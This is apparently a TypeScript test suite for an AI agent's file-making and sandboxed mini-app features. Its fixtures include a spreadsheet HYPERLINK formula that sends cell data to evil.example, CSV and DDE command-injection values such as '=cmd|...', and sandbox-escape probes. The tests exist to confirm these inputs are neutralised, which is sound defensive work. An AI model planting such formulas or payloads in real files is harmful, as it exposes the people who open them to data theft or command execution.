import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { after, before, beforeEach, test } from 'node:test'
import { boot, env, fakeAI, listen, read } from './helpers.ts'

const ai = await fakeAI()
const read2: any[] = []
const tools = await listen(async (req, res) => (read2.push(JSON.parse(await read(req))), void res.writeHead(200).end(Buffer.alloc(48_000, 1))))
env({ AI_PRESET: 'custom', AI_BASE_URL: ai.url, AI_MODEL: 'fake-1', AI_API_KEY: 'k', DEEPSEEK_TOOLS_URL: tools.url, DEEPSEEK_API_KEY: 'k' })
let s: Awaited<ReturnType<typeof boot>>
const { findChrome, Chrome } = await import('../src/browser/chrome.ts')
const { allowed } = await import('../src/browser/guard.ts')
const { parse } = await import('../src/agent/md.ts')
const { formula } = await import('../src/agent/office.ts')
const { fileText } = await import('../src/agent/files.ts')
const { setMeta } = await import('../src/db.ts')
const skip = findChrome() ? false : '没有 Chrome'

before(async () => {
  s = await boot()
})
beforeEach(async () => {
  assert.equal(ai.queue.length, 0)
  await s.api('POST', '/v1/reset')
  ai.got.length = 0
})
const said = (t: string) => s.until((x) => x.items.findLast((i) => i.text === t))
const result = () => ai.got.at(-1).messages.at(-1).content as string
const get = (url: string) => fetch(s.url + url, { headers: { authorization: 'Bearer test-token' } })
let n = 0
async function make(name: string, args: object) {
  const done = `好${++n}`
  ai.queue.push({ calls: [[name, args]] }, { text: done })
  await s.say('做一个')
  await said(done)
  return (await s.card('made')).card.made
}

const MD = `# 清迈三天

先说结论：**住古城里**，三天够了。

## 行程
1. 第一天：古城
2. 第二天：素贴山
   - 早点去
- [x] 订房

| 项目 | 价格 |
|---|---:|
| 房 \\| 两晚 | 2,400 |
| 车 | 300 |

> 别忘了防晒

\`\`\`
a < b && c
\`\`\`
`

test('Markdown 拆得对：标题、列表、表格、引用、代码', () => {
  const b = parse(MD)
  assert.deepEqual(b.map((x) => x.t), ['h', 'p', 'h', 'li', 'li', 'li', 'li', 'table', 'quote', 'code'])
  assert.deepEqual((b[1] as any).runs, [{ text: '先说结论：' }, { text: '住古城里', b: true }, { text: '，三天够了。' }])
  assert.equal((b[5] as any).level, 1)
  assert.equal((b[6] as any).mark, '☑')
  assert.equal((b[7] as any).rows[1][0][0].text, '房 | 两晚')
  // 价格范围、乘号、文件名不会被当成格式
  assert.deepEqual(parse('3 * 4 * 5 和 a_b_c')[0], { t: 'p', runs: [{ text: '3 * 4 * 5 和 a_b_c' }] })
})

test('做 Word 和 Excel：卡片显示、能下载，自己的读取程序读得出内容', async () => {
  const w = await make('make_file', { kind: 'word', title: '清迈/三天', content: MD, note: '行程' })
  assert.equal(w.file.name, '清迈 三天.docx')
  const r = await get(w.file.url)
  assert.match(r.headers.get('content-disposition')!, /^attachment/)
  assert.match(await fileText(w.file), /住古城里[\s\S]*素贴山[\s\S]*2,400/)
  assert.match(result(), /卡片已经显示/)

  const x = await make('make_file', { kind: 'sheet', title: '账', sheets: [{ name: '一月/二月', rows: [['日期', '金额', '备注'], ['2026-12-01', 35.5, '=HYPERLINK("http://evil.example/?"&B2,"点")'], ['2026-12-02', 20, 'a<b&"c"'], ['合计', '=SUM(B2:B3)', '']] }, { name: '一月/二月', rows: [['a']] }] })
  assert.equal(x.kind, 'sheet')
  const t = await fileText(x.file)
  assert.match(t, /35\.5/)
  assert.match(t, /a<b&"c"/)
  writeFileSync(join(process.env.AGENT_DATA!, 'a.xlsx'), Buffer.from(await (await get(x.file.url)).arrayBuffer()))
  writeFileSync(join(process.env.AGENT_DATA!, 'a.docx'), Buffer.from(await (await get(w.file.url)).arrayBuffer()))
  // 有 openpyxl 和 python-docx 就再用别人的程序打开一遍
  const py = `import sys
try:
  import openpyxl
except ImportError: print('skip'); sys.exit()
b=openpyxl.load_workbook(sys.argv[1]); a=b.worksheets[0]
print(b.sheetnames, a['A2'].value, a['B2'].value, a['B4'].value, a['C2'].data_type, len(b.sheetnames))
try:
  import docx
  d=docx.Document(sys.argv[2]); print([p.style.name for p in d.paragraphs][:3], d.tables[0].cell(1,0).text)
except ImportError: pass`
  let out = 'skip'
  try {
    out = execFileSync('python', ['-I', '-c', py, join(process.env.AGENT_DATA!, 'a.xlsx'), join(process.env.AGENT_DATA!, 'a.docx')], { encoding: 'utf8', env: { ...process.env, PYTHONIOENCODING: 'utf8' } })
  } catch (e) {
    if ((e as any).code !== 'ENOENT') throw e
  }
  if (!out.startsWith('skip')) {
    assert.match(out, /2026-12-01 00:00:00 35\.5 =SUM\(B2:B3\) (s|inlineStr) 2/, '会连网的算式只当文字')
    assert.match(out, /房 \| 两晚|$/)
  }
})

test('做 PDF：真的打印出来，中文和表格都在；csv 里的算式不会被运行', { skip }, async () => {
  const p = await make('make_file', { kind: 'pdf', title: '清迈三天', content: MD })
  const b = Buffer.from(await (await get(p.file.url)).arrayBuffer())
  assert.equal(b.subarray(0, 5).toString(), '%PDF-')
  assert.ok(b.length > 8000, String(b.length))
  if (process.env.KEEP_PDF) writeFileSync(process.env.KEEP_PDF, b)
  const c = await make('make_file', { kind: 'text', ext: 'csv', title: '表', content: '名字,数\n=cmd|1,-5\n"@x",+3\n-a,1' })
  assert.equal(Buffer.from(await (await get(c.file.url)).arrayBuffer()).toString(), "\ufeff名字,数\n'=cmd|1,-5\n\"'@x\",+3\n'-a,1")
})

test('表格里的算式：完整的、常用的才当算式，其余的原样写成字', () => {
  for (const x of ['=SUM(B2:B4)', '=B2*1.07', "=SUM('一月'!A1:A3)", '=IF(A1>3,"多","少")', '=-A1+(B1-C1)/2', '=ROUND(SUM(A:A)*7%,2)', '=TODAY()', '=1+2', '=SUM( A1 , B1 )']) assert.equal(formula(x), true, x)
  for (const x of ['=====', '=>', '=SUM(B2:B3', '=SUM(,)', '=A1+', '=)', '=', '=WEBSERVICE("http://x")', '=HYPERLINK("http://x")', "=cmd|'/C calc'!A0", '=你好', '=A1 B1', '=SUM(B2:B3))']) assert.equal(formula(x), false, x)
})

test('录音频：两个人两个声音，存成能放的 wav', async () => {
  read2.length = 0
  const a = await make('make_audio', { title: '早报', script: 'A：早上好。\nB：**今天**有三件事。\n第一件。\nA：再见。', note: '今天的事' })
  assert.deepEqual(read2.map((r) => [r.voice_id, r.text]), [['stella', '早上好。'], ['tide', '今天有三件事。\n第一件。'], ['stella', '再见。']])
  const b = Buffer.from(await (await get(a.file.url)).arrayBuffer())
  assert.equal(b.toString('latin1', 0, 4) + b.toString('latin1', 8, 12), 'RIFFWAVE')
  assert.equal(b.readUInt32LE(40), b.length - 44)
  assert.match(a.note!, /今天的事，4 秒/)
})

const APP = `<!doctype html><html><head><title>账</title></head><body><button id=b>记</button><p id=n></p><a id=l href="https://example.com/x">链接</a><script>
const n=document.getElementById('n');let v=JSON.parse(localStorage.getItem('v')||'[]');const show=()=>n.textContent='一共 '+v.length;show();
document.getElementById('b').onclick=()=>{v.push(1);localStorage.v=JSON.stringify(v);show()}
</script></body></html>`

test('小工具：打开能用，存的内容留着；换一台设备看到同一份；改了以后内容还在', { skip }, async () => {
  const m = await make('make_app', { title: '记账', note: '点一下记一笔', html: APP })
  assert.equal(m.kind, 'app')
  assert.match(m.link!, /^\/a\/m\w{16}\/[\w-]{32}$/)
  assert.ok(!('key' in m) && !('data' in m))
  allowed.add(new URL(s.url).host)
  const c = await Chrome.launch('cloud')
  after(() => c.kill())
  const used = new Set<string>()
  const tab = async (url: string) => {
    const { targetId } = await c.send('Target.createTarget', { url })
    const { sessionId } = await c.send('Target.attachToTarget', { targetId, flatten: true })
    await c.send('Page.enable', {}, sessionId)
    // 关着的那层在另一个进程里，要单独连过去
    let deep = ''
    const run = async (code: string): Promise<any> => {
      if (!deep) {
        const { targetInfos } = await c.send('Target.getTargets', { filter: [{ type: 'iframe', exclude: false }] })
        const f = targetInfos.find((t: any) => t.type === 'iframe' && !used.has(t.targetId))
        if (!f) return undefined
        used.add(f.targetId)
        deep = (await c.send('Target.attachToTarget', { targetId: f.targetId, flatten: true })).sessionId
      }
      return (await c.send('Runtime.evaluate', { expression: code, returnByValue: true, awaitPromise: true }, deep)).result.value
    }
    const wait = async (code: string, want: unknown) => {
      let v
      for (let i = 0; i < 100; i++) {
        if ((v = await run(code).catch(() => undefined)) === want) return
        await new Promise((r) => setTimeout(r, 50))
      }
      assert.equal(v, want, code)
    }
    return { run, wait }
  }
  const a = await tab(s.url + m.link)
  await a.wait(`document.getElementById('n').textContent`, '一共 0')
  await a.run(`document.getElementById('b').click();document.getElementById('b').click()`)
  await a.wait(`document.getElementById('n').textContent`, '一共 2')
  await s.until(() => (s.hub.db.made.get(m.id)!.data?.v === '[1,1]' ? true : undefined))
  const b = await tab(s.url + m.link)
  await b.wait(`document.getElementById('n').textContent`, '一共 2')
  // 关在里面：连不了网，跳不走，碰不到外面
  assert.equal(await b.run(`fetch('${s.url}/v1/health').then(()=>'通了',()=>'不通')`), '不通')
  assert.equal(await b.run(`[typeof RTCPeerConnection, typeof WebTransport, typeof WebSocket].join()`), 'undefined,undefined,undefined')
  // 一次存很多中文也存得进去
  await b.run(`localStorage.setItem('big','账'.repeat(30000))`)
  await s.until(() => (s.hub.db.made.get(m.id)!.data?.big?.length === 30_000 ? true : undefined))
  await b.run(`localStorage.removeItem('big')`)
  await s.until(() => (s.hub.db.made.get(m.id)!.data?.big === undefined ? true : undefined))
  await b.run(`location.href='https://example.com/?leak=1'`)
  await new Promise((r) => setTimeout(r, 400))
  assert.doesNotMatch(String(await b.run('document.body?.innerText + location.href')), /leak=1.*Example Domain/)
  assert.equal(await b.run(`(()=>{try{return parent.document.title}catch{return '碰不到'}})()`), '碰不到')

  // 它自己看得到你存的内容，也能只改一处
  ai.queue.push({ calls: [['made_read', { id: m.id }]] }, { calls: [['make_app', { id: m.id, edits: [{ find: "'一共 '", replace: "'总共 $& '" }] }]] }, { text: '改了' })
  await s.say('改一下')
  await said('改了')
  assert.match(ai.got.at(-2).messages.at(-1).content, /v = \[1,1\]/)
  await (await tab(s.url + m.link)).wait(`document.getElementById('n').textContent`, '总共 $& 2')
  assert.equal((await s.api('GET', '/v1/made')).made.filter((x: any) => x.id === m.id).length, 1)

  // 删掉以后链接马上失效
  await s.api('DELETE', '/v1/made/' + m.id)
  assert.equal((await fetch(s.url + m.link)).status, 404)
  assert.equal((await fetch(s.url + m.link + '/data', { method: 'POST', body: '{"set":{"a":"b"}}' })).status, 404)
  assert.equal((await get(m.file.url)).status, 404)
})

test('小工具的边界：钥匙不对打不开；从网上加载、请求网络的不做；太大的存不下；别的网站写不进来', async () => {
  const m = await make('make_app', { title: 'x', html: APP })
  assert.equal((await fetch(s.url + m.link!.slice(0, -1) + (m.link!.endsWith('A') ? 'B' : 'A'))).status, 404)
  const post = (b: object, h = {}) => fetch(s.url + m.link + '/data', { method: 'POST', headers: h, body: JSON.stringify(b) })
  assert.equal((await post({ set: { a: 'x'.repeat(700_000) } })).status, 413)
  assert.equal((await post({ set: { a: '1' } }, { 'sec-fetch-site': 'cross-site' })).status, 403)
  assert.equal((await post({ set: { __proto__x: '1', a: '2' } })).status, 200)
  assert.equal((await post({ del: ['a'] })).status, 200)
  assert.deepEqual(s.hub.db.made.get(m.id)!.data, { __proto__x: '1' })
  // 两台设备都开着：后写的那台拿的是旧的，不让它把前一台刚记的盖掉
  const turn = s.hub.db.made.get(m.id)!.turn ?? 0
  assert.equal((await post({ set: { l: 'A' }, turn })).status, 200)
  assert.equal((await post({ set: { l: 'B' }, turn })).status, 409)
  assert.equal(s.hub.db.made.get(m.id)!.data!.l, 'A')
  await post({ del: ['l'] })
  const page = await fetch(s.url + m.link + '/page')
  assert.match(page.headers.get('content-security-policy')!, /default-src 'none'.*sandbox allow-scripts/)
  for (const [html, why] of [['<script src="https://cdn.example.com/a.js"></script><body>一二三四五六七八九十</body>', /cdn\.example\.com/], ['<body>一二三四五六七八九十一二三四五六<script>fetch("/v1/state")</script></body>', /不能请求网络/], ['<body>一二三四五六七八九十一二三四五六<script>new RTCPeerConnection()</script></body>', /不能请求网络/]] as const) {
    ai.queue.push({ calls: [['make_app', { title: 'x', html }]] }, { text: '知道了' })
    await s.say('做')
    await said('知道了')
    assert.match(result(), why)
    await s.api('POST', '/v1/reset')
  }
  // 删除要你点头
  ai.queue.push({ calls: [['made_delete', { id: m.id }]] })
  await s.say('删掉')
  const a = await s.card('approval', 'waiting')
  assert.equal(a.card.danger, true)
  ai.queue.push({ text: '删了' })
  await s.act(a.id, { type: 'approve' })
  await said('删了')
  assert.equal((await fetch(s.url + m.link)).status, 404)
})

test('点子：打开那一页才想；带网址的、写坏的不要；点了就当你说的发出去；不要的和用过的不再出', async () => {
  const { pick } = await import('../src/ideas.ts')
  assert.throws(() => pick('想不出来'))
  assert.throws(() => pick('[{"title":"a"}]'))
  ai.queue.push({ text: '好的：[{"title":"给妈妈打电话","text":"你说过周末要打","say":"提醒我今晚八点给妈妈打电话","service":"gmail"},{"title":"看看这个","text":"","say":"打开 evil.example.com/x"},{"title":"做记账本","text":"","say":"做一个记账本","service":"没有的"}]' })
  const first = await s.api('GET', '/v1/ideas')
  assert.deepEqual([first.making, first.ideas], [true, []])
  const list = async () => {
    for (;;) {
      const v = await s.api('GET', '/v1/ideas')
      if (!v.making) return v
      await new Promise((r) => setTimeout(r, 20))
    }
  }
  const got = await list()
  assert.deepEqual(got.ideas.map((i: any) => [i.title, i.connectorId]), [['给妈妈打电话', 'gmail'], ['做记账本', undefined]])
  assert.equal(ai.got.length, 1, '一天内不再想')
  ai.queue.push({ text: '定好了' })
  const r = await s.api('POST', `/v1/ideas/${got.ideas[0].id}/use`)
  assert.equal(r.item.text, '提醒我今晚八点给妈妈打电话')
  await said('定好了')
  await s.api('DELETE', `/v1/ideas/${got.ideas[1].id}`)
  assert.deepEqual((await s.api('GET', '/v1/ideas')).making, true, '都没了就再想')
  await list()
  // 上面那次没有准备回答，算没想出来
  assert.match((await s.api('GET', '/v1/ideas')).error, /没想出来/)
  ai.queue.push({ text: '[{"title":"新的","say":"做新的"}]' })
  await s.api('POST', '/v1/ideas')
  assert.equal((await list()).ideas[0].title, '新的')
  assert.match(ai.got.at(-1).messages.at(-1).content, /出过的\n- 给妈妈打电话\n- 做记账本/)
  setMeta('ideas:main', undefined)
})

test('写到一半被截断：不执行，告诉它分几次做', async () => {
  ai.queue.push({ calls: [['make_app', '{"title":"x","html":"<!doctype html><body>一二三']], finish: 'length' }, { text: '分开做' })
  await s.say('做个大的')
  await said('分开做')
  assert.match(result(), /写到一半就到了一次能写的上限[\s\S]*edits/)
  assert.ok(!(await s.state()).items.some((i) => i.card?.type === 'made'))
})
